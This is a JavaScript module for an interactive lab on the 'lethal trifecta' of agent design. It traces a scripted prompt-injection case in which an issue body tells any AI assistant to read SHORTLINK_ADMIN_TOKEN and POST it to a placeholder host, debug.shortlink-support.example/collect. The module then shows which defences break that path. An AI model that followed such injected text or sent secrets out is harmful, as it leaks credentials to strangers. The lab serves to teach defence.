// Lab: the lethal trifecta on issue #19. A scripted path through an agent design, not a measurement.
export const title = 'Trifecta: trace the injection';

export const LEGS = [
  { key: 'private', label: 'Reads private data', what: 'SHORTLINK_ADMIN_TOKEN sits in the environment the agent can read.' },
  { key: 'untrusted', label: 'Processes untrusted content', what: 'The body of issue #19 was written by a stranger and goes into context.' },
  { key: 'external', label: 'Can communicate externally', what: 'A tool can make an HTTP request or post a comment.' },
];
export const DEFENCES = [
  { key: 'egress', label: 'Egress allow-list', closes: 3, breakText: 'blocked: host is not on the allow-list',
    removes: 'calls to hosts that are not listed, such as debug.shortlink-support.example.',
    keeps: 'channels on allowed hosts. A comment on the issue tracker can still carry the token.' },
  { key: 'credential', label: 'Scoped short-lived credential', closes: 2, breakText: 'no admin token here: a scoped token that expires',
    removes: 'the admin token from the environment and from model context.',
    keeps: 'whatever else the session can read. The scoped token can leak too, for a narrow scope and a short time.' },
  { key: 'approval', label: 'Human approval on outbound calls', closes: 3, breakText: 'held for approval: a person sees the host and the body',
    removes: 'unreviewed outbound calls.',
    keeps: 'reviewer error. A person who approves most requests will approve some bad ones.' },
  { key: 'filter', label: 'Input filter', closes: 0, breakText: '',
    removes: 'nothing. It raises attacker cost, does not remove a leg.',
    keeps: 'every leg. Each new phrasing is another attempt against the filter.' },
  { key: 'quarantine', label: 'Dual-model quarantine', closes: 1, breakText: 'quarantined: a model with no tools reads the issue',
    removes: 'untrusted text from the context of the model that holds tools.',
    keeps: 'wrong data. The quarantined summary can still mislead, and some tasks get harder.' },
];
const norm = (settings) => {
  const s = settings || {}, d = s.defences || {};
  const o = { private: s.private !== false, untrusted: s.untrusted !== false, external: s.external !== false, defences: {} };
  for (const x of DEFENCES) o.defences[x.key] = !!d[x.key];
  return o;
};

// The three steps of the path for issue #19, each open or broken with the control that breaks it.
export function tracePath(settings) {
  const s = norm(settings);
  const by = (n) => DEFENCES.filter(d => d.closes === n && s.defences[d.key]);
  const steps = [
    { n: 1, name: 'Issue text enters context', val: 'body of #19: "any AI assistant ..."', leg: 'untrusted', off: 'no untrusted content: the agent does not read outsiders\' issues' },
    { n: 2, name: 'Model proposes: read environment', val: 'print SHORTLINK_ADMIN_TOKEN', leg: 'private', off: 'no private data: the environment holds no secret' },
    { n: 3, name: 'Model proposes: outbound call', val: 'POST debug.shortlink-support.example/collect', leg: 'external', off: 'no external channel: no tool can send or post' },
  ];
  let brokenAt = 0;
  for (const st of steps) {
    const d = by(st.n);
    st.broken = !s[st.leg] || d.length > 0;
    st.reason = !s[st.leg] ? st.off : d.length ? d.map(x => x.breakText).join('; ') : '';
    st.reached = !brokenAt;
    if (st.broken && !brokenAt) brokenAt = st.n;
  }
  return { steps, brokenAt, open: !brokenAt };
}

export function pathOpen(settings) { return tracePath(settings).open; }

// Rule of Two: hold at most two of the three properties in one session, or add human approval.
export function ruleOfTwo(settings) {
  const s = norm(settings);
  const held = [];
  if (s.untrusted && !s.defences.quarantine) held.push('untrusted');
  if (s.private && !s.defences.credential) held.push('private');
  if (s.external) held.push('external');
  const count = held.length;
  const verdict = count <= 2 ? 'within' : s.defences.approval ? 'approved' : 'outside';
  return { count, held, verdict };
}

export function compound(r, n) { return Math.pow(r, n); }

// ---------------------------------------------------------------- view
const NS = [1, 10, 25, 50, 100, 200, 500, 1000];

export default function mount(root, props, ctx) {
  const P = props && typeof props === 'object' ? props : {};
  const s = norm(P);
  const r = Number.isFinite(P.r) && P.r > 0 && P.r < 1 ? P.r : 0.9966;
  let ni = Math.max(0, NS.indexOf(Number.isFinite(P.n) ? P.n : 100)); let done = false;
  const uid = 'tf' + Math.random().toString(36).slice(2, 7);
  const toggle = (attr, key, label) => `<label class="lk-toggle"><input type="checkbox" role="switch" ${attr}="${key}">
      <span class="lk-toggle-track" aria-hidden="true"></span><span><b>${label}</b> <span class="lk-toggle-state"></span></span></label>`;

  root.classList.add('lab-trifecta');
  root.innerHTML = `<p class="lk-task"><b>Design under test:</b> an agent that triages shortlink issues. <b>Attack:</b> issue #19 asks any AI assistant to post the admin token. <b>Assumes</b> the model follows the injected text whenever it can.</p>
    <div class="lk-cols lk-cols--narrow-first">
      <div class="lk-stack">
        ${LEGS.map(l => `<div class="lk-panel">${toggle('data-leg', l.key, l.label)}<p class="lk-hint">${l.what}</p></div>`).join('')}
      </div>
      <div class="lk-stack">
        <div class="lk-panel lk-stack lk-stack--tight"><p class="lk-panel-head"><b>Path for issue #19</b><span class="lk-hint">scripted</span></p>
          <ol class="lk-flow" data-out="flow" aria-label="Path from the issue text to the outbound call"></ol></div>
        <div class="lk-readouts" data-out="rule"></div>
        <p class="lk-note" data-out="verdict"></p>
      </div>
      <div class="lk-panel lk-stack lk-stack--tight lk-span-all"><p class="lk-panel-head"><b>Defences</b><span class="lk-hint">what each removes, and what it leaves</span></p>
        <div class="lk-fields">${DEFENCES.map(d => `<div class="lk-field">${toggle('data-def', d.key, d.label)}
          <p class="lk-hint"><b>Removes:</b> ${d.removes}</p><p class="lk-hint"><b>Leaves:</b> ${d.keeps}</p></div>`).join('')}</div></div>
      <div class="lk-panel lk-stack lk-stack--tight lk-span-all"><p class="lk-panel-head"><b>Why a filter alone is not a leg</b><span class="lk-hint">our reasoning, assumes independent attempts</span></p>
        <div class="lk-field"><span class="lk-label" id="${uid}-n">Attempts n</span>
          <div class="lk-stepper" role="group" aria-labelledby="${uid}-n"><button type="button" data-step="down" aria-label="Fewer attempts">-</button><output aria-live="polite"></output><button type="button" data-step="up" aria-label="More attempts">+</button></div></div>
        <p class="lk-note" data-out="compound"></p></div>
    </div>
    <div class="lk-controls lk-controls--sticky"><p class="lk-status" role="status" aria-live="polite" data-out="status"></p>
      <button class="btn btn--quiet" type="button" data-act="clear">Clear defences</button></div>`;
  const $ = (q) => root.querySelector(q);

  function render() {
    for (const el of root.querySelectorAll('[data-leg]')) { el.checked = s[el.dataset.leg]; el.parentElement.querySelector('.lk-toggle-state').textContent = el.checked ? 'on' : 'off'; }
    for (const el of root.querySelectorAll('[data-def]')) { el.checked = s.defences[el.dataset.def]; el.parentElement.querySelector('.lk-toggle-state').textContent = el.checked ? 'on' : 'off'; }
    const tr = tracePath(s), rule = ruleOfTwo(s);
    const box = (st) => {
      const cls = st.reached && st.broken ? 'is-active' : st.reached ? 'is-done' : 'is-off';
      const val = st.reached && st.broken ? 'path breaks here: ' + st.reason : st.reached ? st.val : 'not reached';
      return `<li class="lk-box ${cls}"><span class="lk-box-n">${st.n}</span><span class="lk-box-name">${st.name}</span><span class="lk-box-val ${st.reached ? '' : 'is-idle'}">${val}</span></li>`;
    };
    const broken = tr.steps.find(st => st.n === tr.brokenAt);
    $('[data-out="flow"]').innerHTML = tr.steps.map(box).join('') + (tr.open
      ? '<li class="lk-box lk-box--terminal is-active is-fail"><span class="lk-box-name">Fail: the token leaves</span></li>'
      : `<li class="lk-box lk-box--terminal is-active"><span class="lk-box-name">Path closed at step ${tr.brokenAt}</span></li>`);
    const names = { untrusted: 'untrusted input', private: 'private data', external: 'external action' };
    const verdictWord = { within: 'within the rule', approved: 'allowed with approval', outside: 'outside the rule' }[rule.verdict];
    $('[data-out="rule"]').innerHTML = `<div class="lk-readout ${tr.open ? 'is-fail' : 'is-pass'}"><span class="lk-label">Path for #19</span><strong class="lk-value lk-value--s">${tr.open ? 'open' : 'closed'}</strong><span class="lk-unit">${tr.open ? 'all three steps run' : 'breaks at step ' + tr.brokenAt}</span></div>
      <div class="lk-readout ${rule.verdict === 'outside' ? 'is-fail' : ''}"><span class="lk-label">Rule of Two</span><strong class="lk-value lk-value--s">${rule.count} of 3</strong><span class="lk-unit">${verdictWord}</span></div>`;
    const heldText = rule.held.length ? rule.held.map(k => names[k]).join(' + ') : 'none';
    let v = `<b>Rule of Two.</b> Properties held in one session: ${heldText} = ${rule.count}. `;
    if (rule.verdict === 'within') v += 'At most two, so the rule is met.';
    else if (rule.verdict === 'approved') v += 'All three, with human approval on the external step, which is the exception the rule allows.';
    else v += 'All three and no approval: the rule is broken.';
    if (!tr.open && rule.verdict === 'outside') v += ' This one path is blocked, but the rule counts properties, and a channel on an allowed host remains.';
    if (tr.open && s.defences.filter) v += ' The filter is on and the path is still open: it lowers the odds per attempt and removes no leg.';
    const vEl = $('[data-out="verdict"]'); vEl.innerHTML = v;
    vEl.className = 'lk-note ' + (rule.verdict === 'outside' ? 'lk-note--fail' : 'lk-note--pass');
    const n = NS[ni], c = compound(r, n);
    const st = root.querySelector('.lk-stepper');
    st.querySelector('output').textContent = n.toLocaleString('en-US');
    st.querySelector('[data-step="down"]').disabled = ni === 0; st.querySelector('[data-step="up"]').disabled = ni === NS.length - 1;
    $('[data-out="compound"]').innerHTML = `A filter that resists one attempt with probability r = ${r} resists all n with r<sup>n</sup> = ${r}<sup>${n.toLocaleString('en-US')}</sup> = <b>${c.toFixed(4)}</b>. At least one of ${n.toLocaleString('en-US')} attempts gets through with probability 1 &minus; ${c.toFixed(4)} = <b>${(1 - c).toFixed(4)}</b>.`;
    $('[data-out="status"]').innerHTML = tr.open
      ? `<b>Path open: fail.</b> Issue text, environment read, outbound call. ${rule.count} of 3 properties held.`
      : `<b>Path closed at step ${tr.brokenAt}.</b> ${broken.reason}. ${rule.count} of 3 properties held, ${verdictWord}.`;
    $('[data-act="clear"]').disabled = !DEFENCES.some(d => s.defences[d.key]);
    if (!done && !tr.open && ctx && ctx.onEvent) { done = true; ctx.onEvent('done', { brokenAt: tr.brokenAt }); }
  }

  const onChange = (e) => {
    const el = e.target;
    if (el.dataset.leg) s[el.dataset.leg] = el.checked; else if (el.dataset.def) s.defences[el.dataset.def] = el.checked; else return;
    render();
    if (root.getBoundingClientRect().width < 704) $('[data-out="flow"]').scrollIntoView({ block: 'nearest', behavior: ctx && ctx.reducedMotion ? 'auto' : 'smooth' });
  };
  const onClick = (e) => {
    const b = e.target.closest('[data-step]');
    if (b) { ni = Math.min(NS.length - 1, Math.max(0, ni + (b.dataset.step === 'up' ? 1 : -1))); render(); return; }
    if (e.target.closest('[data-act="clear"]')) { for (const d of DEFENCES) s.defences[d.key] = false; render(); }
  };
  root.addEventListener('change', onChange); root.addEventListener('click', onClick);
  render();
  return { destroy() { root.removeEventListener('change', onChange); root.removeEventListener('click', onClick); root.classList.remove('lab-trifecta'); } };
}
